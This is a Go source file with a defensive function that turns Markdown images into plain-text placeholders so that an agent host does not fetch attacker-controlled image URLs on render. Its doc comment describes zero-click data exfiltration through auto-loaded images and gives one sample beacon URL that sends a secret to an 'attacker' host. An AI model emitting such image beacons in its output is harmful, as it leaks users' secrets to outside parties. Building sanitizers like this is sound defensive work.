package emit

import "strings"

// DefangImages rewrites Markdown image syntax into inert text. An agent host that
// auto-renders Markdown will fetch an image URL on render, so an attacker-controlled
// image (![](https://attacker/log?d=SECRET)) is a zero-click data-exfiltration
// beacon. Converting images to plain text ([image: alt — url]) removes the auto-load
// while preserving the alt text and URL for the model. Ordinary links are untouched.
//
// An image's alt text may hold escaped and nested brackets, so its end is found
// by matching them. Where a Markdown parser could see it otherwise (a bracket in
// a code span, an image inside another's alt text), the "![" is escaped instead,
// so that no later "](" in the paragraph closes an image.
//
// It covers inline images only. Reference images (![alt][ref]) and raw <img>
// tags cannot come out of Markdown(), but a Markdown document served as such may
// hold them.
func DefangImages(md string) string {
	if !strings.Contains(md, "![") {
		return md
	}
	closing := matchBrackets(md)
	// Each finder only moves forward, which keeps the scan linear on a long run
	// of "![".
	var (
		nextParen = finder{at: -1, find: func(from int) int { return indexFrom(md, ")", from) }}
		nextClose = finder{at: -1, find: func(from int) int { return indexFrom(md, "](", from) }}
		nextPara  = finder{at: -1, find: func(from int) int { return paragraphEnd(md, from) }}
		nextImage = finder{at: -1, find: func(from int) int { return indexFrom(md, "![", from) }}
		nextOther = finder{at: -1, find: func(from int) int { return indexAnyFrom(md, "`<", from) }}
	)
	var b strings.Builder
	b.Grow(len(md))
	pos := 0 // md[:pos] is written
	for {
		i := strings.Index(md[pos:], "![")
		if i < 0 {
			break
		}
		i += pos
		b.WriteString(md[pos:i])
		pos = i + len("![")

		end, closed := closing[i+1]
		image := closed && strings.HasPrefix(md[end+1:], "(")
		// Another "![" inside is written on its own, which can change what closes
		// this one. (Nor may nextParen search past it.)
		nested := closed && nextImage.from(pos) < end
		if image && !nested {
			if paren := nextParen.from(end + 2); paren < len(md) {
				if text, ok := inertImage(md[pos:end], md[end+2:paren]); ok {
					if i > 0 && md[i-1] == '!' {
						b.WriteByte('\\') // "!" before the placeholder's "[" would open an image
					}
					b.WriteString(text)
					pos = paren + 1
					continue
				}
			}
		}
		// Plain brackets, as in Rust's "#![no_std]": closed, with nothing after them
		// to make an image and nothing inside that hides a bracket from a parser.
		plain := closed && !image && !nested && nextOther.from(pos) > end
		if !plain && nextClose.from(pos) < nextPara.from(pos) {
			b.WriteString(`!\[`)
		} else {
			b.WriteString("![")
		}
	}
	b.WriteString(md[pos:])
	return b.String()
}

// inertImage returns the text that stands for an image, given what its brackets
// and its parentheses hold. It reports false when the latter hold another "![",
// which the text would repeat.
func inertImage(alt, dest string) (string, bool) {
	if strings.Contains(dest, "![") {
		return "", false
	}
	alt, url := strings.TrimSpace(alt), strings.TrimSpace(dest)
	if i := strings.IndexAny(url, " \t"); i >= 0 { // drop a trailing "title"
		url = url[:i]
	}
	switch {
	case alt != "" && url != "":
		return "[image: " + alt + " — " + url + "]", true
	case url != "":
		return "[image: " + url + "]", true
	case alt != "":
		return "[image: " + alt + "]", true
	default:
		return "[image]", true
	}
}

// finder remembers the last match of a forward search, and searches again only
// from beyond it.
type finder struct {
	at   int
	find func(from int) int
}

func (f *finder) from(i int) int {
	if f.at < i {
		f.at = f.find(i)
	}
	return f.at
}

// matchBrackets maps the offset of each "[" in md that opens an image to its
// matching "]". Escaped brackets do not count, and no pair spans a blank line.
func matchBrackets(md string) map[int]int {
	pairs := map[int]int{}
	var stack []int
	for i := 0; i < len(md); i++ {
		switch md[i] {
		case '\\':
			if i+1 < len(md) && isASCIIPunct(md[i+1]) {
				i++
			}
		case '[':
			stack = append(stack, i)
		case ']':
			if n := len(stack); n > 0 {
				if open := stack[n-1]; open > 0 && md[open-1] == '!' {
					pairs[open] = i
				}
				stack = stack[:n-1]
			}
		case '\n':
			if blankLineAt(md, i+1) {
				stack = stack[:0]
			}
		}
	}
	return pairs
}

// paragraphEnd returns the offset of the first blank line after from, or len(md).
func paragraphEnd(md string, from int) int {
	for {
		i := indexFrom(md, "\n", from)
		if i == len(md) || blankLineAt(md, i+1) {
			return i
		}
		from = i + 1
	}
}

// blankLineAt reports whether the line starting at i holds only whitespace.
func blankLineAt(md string, i int) bool {
	for ; i < len(md); i++ {
		switch md[i] {
		case ' ', '\t', '\r':
		case '\n':
			return true
		default:
			return false
		}
	}
	return true
}

// indexFrom is strings.Index from an offset, and len(s) when there is no match.
func indexFrom(s, substr string, from int) int {
	if i := strings.Index(s[from:], substr); i >= 0 {
		return from + i
	}
	return len(s)
}

// indexAnyFrom is indexFrom for any of the characters in chars.
func indexAnyFrom(s, chars string, from int) int {
	if i := strings.IndexAny(s[from:], chars); i >= 0 {
		return from + i
	}
	return len(s)
}
